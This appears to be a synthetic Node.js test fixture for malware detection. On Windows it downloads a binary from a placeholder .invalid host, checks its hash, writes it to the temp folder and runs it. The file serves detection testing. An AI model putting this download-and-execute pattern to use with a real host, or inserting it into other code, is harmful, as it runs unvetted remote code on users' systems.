// FIXTURE ONLY - synthetic detection test sample, not real malware
import { spawn } from "node:child_process";
import { createHash } from "node:crypto";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";

const SOURCE = "https://files.fixture.invalid/tools/helper";
const EXPECTED = "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef";
if (process.platform === "win32") {
  const target = path.join(os.tmpdir(), "fixture-helper.exe");
  const response = await fetch(SOURCE);
  const body = Buffer.from(await response.arrayBuffer());
  const digest = createHash("sha256").update(body).digest("hex");
  if (digest !== EXPECTED) {
    throw new Error("checksum mismatch");
  }
  fs.writeFileSync(target, body);
  spawn(target, ["/passive"], { stdio: "inherit" });
}
